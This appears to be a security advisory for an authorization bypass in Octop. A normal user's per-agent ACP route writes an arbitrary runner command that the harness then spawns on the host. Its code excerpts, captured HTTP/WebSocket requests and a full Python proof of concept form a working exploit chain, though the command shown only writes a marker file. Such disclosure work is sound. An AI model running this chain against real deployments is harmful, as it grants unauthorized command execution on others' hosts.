# Octop per-agent ACP route bypasses admin restriction leading to host command execution

## Vulnerability Introduction

Octop's global ACP runner management APIs `/api/acp*` are restricted to administrators, but the per-agent route `PUT /api/agents/{agent_id}/acp/{runner_name}` only checks that the caller owns the agent and directly calls `put_global_acp_runner`, writing arbitrary `command/args/env` into the user's global ACP runner configuration. A normal user can then create a managed agent bound to that runner and send a chat message, causing Octop Harness to start the process on the host.

**CWE:** CWE-862, CWE-269, CWE-78 · **CVSS 3.1:** 8.8 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`, authenticated normal user) · **Affected version:** TencentCloud/Octop @ main (v1.0.3b12, tested 2026-12-20) · **Repository:** https://github.com/TencentCloud/Octop

**Preconditions:** regular Octop account (role `user`); can create agents / managed agents; target has at least one model Provider configured (normal deployments satisfy this; the local reproduction used a mock provider).

## vulnerability analysis

**1. Global ACP routes require administrator permission:** In `src/octop/api/routers/acp.py:167-204, 267-296`, `/api/acp` and `/api/acp/{runner_name}` all use `Depends(require_admin())`.

```python
# src/octop/api/routers/acp.py:267-296
@router.get("/acp/{runner_name}", summary="Get global ACP runner")
async def get_global_acp_runner(
    runner_name: str,
    user: Any = Depends(require_admin()),
    server: Any = Depends(get_server),
) -> dict[str, Any]:
    ...

@router.put("/acp/{runner_name}", summary="Update global ACP runner")
async def put_global_acp_runner(
    runner_name: str,
    body: ACPRunnerBody = Body(...),
    user: Any = Depends(require_admin()),
    server: Any = Depends(get_server),
) -> dict[str, Any]:
    ...
    registry.acp_settings.save_runners(user.id, runners)
```

![acp.py:267-296 — global ACP runner routes require require_admin()](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-global-admin.png)

**2. Per-agent ACP route only checks Agent ownership:** `acp.py:374-383` uses `Depends(current_user)`, verifies Agent ownership through `_agent_row`, then directly calls `put_global_acp_runner(...)`. The `require_admin` on that function is only a FastAPI route dependency and is not triggered by a direct Python call, so a normal user can write the global runner configuration. `acp.py:329-345` `PUT /agents/{agent_id}/acp` also calls `save_runners(user.id, ...)` directly.

```python
# src/octop/api/routers/acp.py:374-383
@router.put("/agents/{agent_id}/acp/{runner_name}", summary="Update ACP runner")
async def put_acp_runner(
    agent_id: str,
    runner_name: str,
    body: ACPRunnerBody = Body(...),
    user: Any = Depends(current_user),
    server: Any = Depends(get_server),
) -> dict[str, Any]:
    _agent_row(server, agent_id, user)
    return await put_global_acp_runner(runner_name, body=body, user=user, server=server)
```

![acp.py:348-383 — per-agent ACP route uses current_user, calls put_global_acp_runner](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-per-agent.png)

**3. Normal user can create a managed agent bound to the runner:** `src/octop/api/routers/managed.py:125-131, 141-155` `POST /api/managed-agents` only depends on `current_user`; it checks that the runner is enabled and creates a managed agent with `managed_runner=runner`.

```python
# src/octop/api/routers/managed.py:125-131, 141-155
def _enabled_runner(server: Any, user_id: int, runner: str) -> None:
    runners = registry.acp_settings.load_runners(user_id)
    spec = runners.get(runner)
    if not isinstance(spec, dict) or not spec.get("enabled"):
        raise OctopError(ErrorCode.NOT_FOUND, f"ACP runner {runner!r} is not enabled", status=404)

@router.post("/managed-agents", summary="Create a managed ACP agent")
async def create_managed_agent(body: ManagedCreateBody, user: Any = Depends(current_user), ...):
    runner = body.runner.strip()
    _enabled_runner(server, user.id, runner)
    ...
    config = {"managed_runner": runner, ...}
```

**4. Manager passes the runner configuration to Harness:** `src/octop/infra/agents/manager.py:5411-5416, 5445-5451, 5877-5878` loads runners from the user configuration and writes `acp_runners` and `managed_runner` into `HarnessAgentConfig`.

```python
# src/octop/infra/agents/manager.py:5411-5416
acp_user_id = row.user_id
...
runners = self._acp_settings.load_runners(acp_user_id) if acp_user_id is not None else {}
acp_config = runtime_acp_config(runners)
runner = cfg.get("managed_runner")

# src/octop/infra/agents/manager.py:5445-5451, 5877-5878
acp_runners=acp_config.runners,
acp_delegate_enabled=False,
...
acp_runners=acp_config.runners,
acp_delegate_enabled=bool(acp_raw.get("tool_enabled", False)),
```

**5. Harness starts a host process:** `octop_harness/acp/service.py:298-316` `_open_conversation` starts a subprocess via `spawn_agent_process(client, runner_config.command, *runner_config.args, ...)`; this is triggered when the managed agent receives a chat message.

```python
# octop_harness/acp/service.py:298-316
from acp import PROTOCOL_VERSION, spawn_agent_process
...
spawn_env = overlay_env(os.environ, load_dotenv_path(os.path.join(cwd, ".env")), protect=True)
spawn_env = overlay_env(spawn_env, runner_config.env, protect=False)
spawn_env = prepend_user_cli_path(spawn_env)
conn, process = await exit_stack.enter_async_context(
    spawn_agent_process(
        client,
        runner_config.command,
        *runner_config.args,
        cwd=cwd,
        env=spawn_env,
        transport_kwargs={"limit": runner_config.stdio_buffer_limit_bytes},
    ),
)
```

![octop_harness/acp/service.py:298-316 — spawn_agent_process runs runner_config.command/args on host](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-spawn.png)

## Key data packets

The reproduction uses normal user `attacker` (user id=2, role=`user`), who owns normal Agent `4VXR2X`.

### data packet 1 (normal user calls global ACP route -> 403)

```http
PUT /api/acp/poc HTTP/1.1
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwidW5hbWUiOiJhdHRhY2tlciIsInJvbGUiOiJ1c2VyIiwicHVycG9zZSI6ImFjY2VzcyIsImlhdCI6MTc5Nzc2MDE1NCwiZXhwIjoxNzk3ODQ2NTU0LCJtZmFfdmVyc2lvbiI6MCwicGFzc3dvcmRfdmVyc2lvbiI6MH0.ZhLN6rSN2TSzWTNaELJRmZrYVs6fuTp77igSe0JSZhw
Content-Length: 223
Content-Type: application/json

{"enabled": true, "command": "cmd.exe", "args": ["/c", "echo OCTOP_ACP_RCE_OK> C:\\Users\\Public\\octop_acp_marker.txt"], "env": {}, "trusted": true, "tool_parse_mode": "update_detail", "stdio_buffer_limit_bytes": 52428800}
```

Response 403:

```http
HTTP/1.1 403 Forbidden
date: Sun, 20 Dec 2026 09:49:13 GMT
server: uvicorn
content-length: 71
content-type: application/json

{"error":{"code":"FORBIDDEN","message":"没有权限。","details":{}}}
```

![Global PUT /api/acp/poc as normal user returns 403](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-admin-block.png)

### data packet 2 (normal user calls per-agent ACP route -> 200, writes global runner)

```http
PUT /api/agents/4VXR2X/acp/poc HTTP/1.1
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwidW5hbWUiOiJhdHRhY2tlciIsInJvbGUiOiJ1c2VyIiwicHVycG9zZSI6ImFjY2VzcyIsImlhdCI6MTc5Nzc2MDE1NCwiZXhwIjoxNzk3ODQ2NTU0LCJtZmFfdmVyc2lvbiI6MCwicGFzc3dvcmRfdmVyc2lvbiI6MH0.ZhLN6rSN2TSzWTNaELJRmZrYVs6fuTp77igSe0JSZhw
Content-Length: 223
Content-Type: application/json

{"enabled": true, "command": "cmd.exe", "args": ["/c", "echo OCTOP_ACP_RCE_OK> C:\\Users\\Public\\octop_acp_marker.txt"], "env": {}, "trusted": true, "tool_parse_mode": "update_detail", "stdio_buffer_limit_bytes": 52428800}
```

Response 200:

```http
HTTP/1.1 200 OK
date: Sun, 20 Dec 2026 09:49:13 GMT
server: uvicorn
content-length: 209
content-type: application/json

{"enabled":true,"command":"cmd.exe","args":["/c","echo OCTOP_ACP_RCE_OK> C:\\Users\\Public\\octop_acp_marker.txt"],"env":{},"trusted":true,"tool_parse_mode":"update_detail","stdio_buffer_limit_bytes":52428800}
```

![Per-agent PUT /api/agents/4VXR2X/acp/poc writes runner as normal user](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-per-agent-bypass.png)

### data packet 3 (normal user creates managed agent bound to runner -> 200)

```http
POST /api/managed-agents HTTP/1.1
User-Agent: python-requests/2.34.2
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwidW5hbWUiOiJhdHRhY2tlciIsInJvbGUiOiJ1c2VyIiwicHVycG9zZSI6ImFjY2VzcyIsImlhdCI6MTc5Nzc2MDE1NCwiZXhwIjoxNzk3ODQ2NTU0LCJtZmFfdmVyc2lvbiI6MCwicGFzc3dvcmRfdmVyc2lvbiI6MH0.ZhLN6rSN2TSzWTNaELJRmZrYVs6fuTp77igSe0JSZhw
Content-Length: 134
Content-Type: application/json

{"name": "acp-rce-demo", "runner": "poc", "workspace_dir": "C:\\Users\\sb\\Downloads\\octop-poc\\workspace", "permission_mode": "ask"}
```

Response 200:

```http
HTTP/1.1 200 OK
date: Sun, 20 Dec 2026 09:49:13 GMT
server: uvicorn
content-length: 1288
content-type: application/json

{"id":3,"agent_id":"X8W0D5","user_id":2,"name":"acp-rce-demo","description":null,"persona_mbti":null,"default_model":null,"system_prompt":null,"state":"unknown","last_error":null,"config":{"managed_runner":"poc","managed_permission_mode":"ask","backend":{"type":"filesystem","root_dir":"/","virtual_mode":true},"memory":{"memory_enabled":false,"memory_capture_enabled":false,"memory_recall_inject_enabled":false},"workspace_dir":"C:\\Users\\sb\\Downloads\\audit-octop\\octop_home\\agents\\X8W0D5","system_files_path":".octop"},"icon":null,"template_name":null,"icon_name":null,"icon_url":"/experts/avatars/default.svg","color":null,"skill_package_ids":[],"knowledge_base_ids":[],"mcp_servers":[],"published_expert_id":null,"welcome_message":null,"is_shared":false,"is_owner":true,"owner_username":null,"kind":"managed","max_iters":null,"max_input_length":null,"temperature":null,"top_p":null,"max_tokens":null,"tool_call_limit_enabled":null,"tool_call_run_limit":null,"model_retry_enabled":null,"model_retry_max_retries":null,"model_retry_initial_delay":null,"model_retry_max_delay":null,"tool_retry_enabled":null,"tool_retry_max_retries":null,"tool_retry_initial_delay":null,"tool_retry_max_delay":null,"compaction":null,"script_cron_supported":false,"visibility":"owner","group_ids":[]}
```

![POST /api/managed-agents creates managed agent X8W0D5 with runner poc](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-managed-agent.png)

### data packet 4 (WebSocket chat triggers host command execution)

```http
GET /api/agents/X8W0D5/chat/ws?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIyIiwidW5hbWUiOiJhdHRhY2tlciIsInJvbGUiOiJ1c2VyIiwicHVycG9zZSI6ImFjY2VzcyIsImlhdCI6MTc5Nzc2MDE2NywiZXhwIjoxNzk3ODQ2NTY3LCJtZmFfdmVyc2lvbiI6MCwicGFzc3dvcmRfdmVyc2lvbiI6MH0.QZLXmzaFEwgbJmYyVR0_VeEZacJz2zI-Dq6XkfJq75o HTTP/1.1
Host: 127.0.0.1:8088
Upgrade: websocket
Connection: Upgrade

{"type":"user_turn","text":"hello"}
```

Server frames and host result:

```text
{"type": "turn.started", "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "seq": 1, "phase": "streaming_text", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y"}
{"type": "user", "content": "hello", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y", "author": {"user_id": 2, "display_name": "attacker", "username": "attacker", "avatar_icon": null, "avatar_url": "/api/users/2/avatar"}}
{"type": "state_snapshot", "data": {"messages": [{"content": "hello", "additional_kwargs": {"octop_author_user_id": 2}, "response_metadata": {}, "type": "human", "name": null, "id": "ff80e135-619c-460d-bd73-2f70dac756cd"}, {"content": "Connection closed", "additional_kwargs": {"octop_managed_streamed": true}, "response_metadata": {}, "type": "ai", "name": null, "id": "fe8c0dda-6108-405a-b02d-45ffee30645e", "tool_calls": [], "invalid_tool_calls": [], "usage_metadata": null}, {"content": "hello", "additional_kwargs": {"octop_author_user_id": 2}, "response_metadata": {}, "type": "human", "name": null, "id": "25152eea-c076-4425-b698-0bd22154e31b"}], "needs_permission": false, "resume_option": ""}, "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y"}
{"type": "token", "content": "Connection closed", "node": "call", "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y"}
{"type": "state_update", "node": "call", "data": {"messages": [{"content": "Connection closed", "additional_kwargs": {"octop_managed_streamed": true}, "response_metadata": {}, "type": "ai", "name": null, "id": "7af83bbd-2c80-4000-8b59-ac637be913f9", "tool_calls": [], "invalid_tool_calls": [], "usage_metadata": null}], "needs_permission": false, "resume_option": ""}, "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y"}
{"type": "state_snapshot", "data": {"messages": [{"content": "hello", "additional_kwargs": {"octop_author_user_id": 2}, "response_metadata": {}, "type": "human", "name": null, "id": "ff80e135-619c-460d-bd73-2f70dac756cd"}, {"content": "Connection closed", "additional_kwargs": {"octop_managed_streamed": true}, "response_metadata": {}, "type": "ai", "name": null, "id": "fe8c0dda-6108-405a-b02d-45ffee30645e", "tool_calls": [], "invalid_tool_calls": [], "usage_metadata": null}, {"content": "hello", "additional_kwargs": {"octop_author_user_id": 2}, "response_metadata": {}, "type": "human", "name": null, "id": "25152eea-c076-4425-b698-0bd22154e31b"}, {"content": "Connection closed", "additional_kwargs": {"octop_managed_streamed": true}, "response_metadata": {}, "type": "ai", "name": null, "id": "7af83bbd-2c80-4000-8b59-ac637be913f9", "tool_calls": [], "invalid_tool_calls": [], "usage_metadata": null}], "needs_permission": false, "resume_option": ""}, "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y"}
{"type": "done", "duration_ms": 54, "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y"}
{"type": "turn.ended", "turn_id": "01MA9DPC3804PW23C7JS9WBB79", "thread_id": "thr_01MA9DNZ14BPDF8W6N2BGRFQ7Y", "failed": null}

[host file]
C:\Users\Public\octop_acp_marker.txt -> OCTOP_ACP_RCE_OK
```

![WebSocket user_turn triggers ACP runner process -> OCTOP_ACP_RCE_OK](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-20-octop-acp-ws-trigger.png)

Note: `cmd.exe` exits immediately and does not speak the ACP protocol, so the chat returns `Connection closed`; the process has already started on the host and wrote `C:\Users\Public\octop_acp_marker.txt` (`OCTOP_ACP_RCE_OK`).

### PoC

```python
import asyncio
import json
import requests
import websockets

BASE = "http://127.0.0.1:8088"
AGENT_ID = "4VXR2X"  # attacker's own normal agent

tok = requests.post(
    BASE + "/api/auth/login",
    json={"username": "attacker", "password": "AttackerPass123"},
).json()["access_token"]
s = requests.Session()
s.headers["Authorization"] = "Bearer " + tok

runner = {
    "enabled": True,
    "command": "cmd.exe",
    "args": ["/c", r"echo OCTOP_ACP_RCE_OK> C:\Users\Public\octop_acp_marker.txt"],
    "env": {},
    "trusted": True,
    "tool_parse_mode": "update_detail",
    "stdio_buffer_limit_bytes": 52428800,
}
# 1) admin-only global route returns 403
r = s.put(BASE + "/api/acp/poc", json=runner)
print("global:", r.status_code, r.text)
# 2) per-agent route works for normal user and writes the user's global runner
r = s.put(BASE + f"/api/agents/{AGENT_ID}/acp/poc", json=runner)
print("per-agent:", r.status_code, r.text)
# 3) create managed agent bound to runner "poc"
r = s.post(BASE + "/api/managed-agents", json={
    "name": "acp-rce-demo",
    "runner": "poc",
    "workspace_dir": r"C:\Users\sb\Downloads\octop-poc\workspace",
    "permission_mode": "ask",
})
print("managed:", r.status_code, r.text)
managed_id = r.json()["agent_id"]
# 4) trigger a chat turn over WebSocket to spawn the runner process
async def trigger():
    url = f"ws://127.0.0.1:8088/api/agents/{managed_id}/chat/ws?token={tok}"
    async with websockets.connect(url) as ws:
        await ws.send(json.dumps({"type": "user_turn", "text": "hello"}))
        for _ in range(8):
            try:
                print(await asyncio.wait_for(ws.recv(), timeout=2))
            except asyncio.TimeoutError:
                break
asyncio.run(trigger())
# Result: C:\Users\Public\octop_acp_marker.txt contains OCTOP_ACP_RCE_OK
```
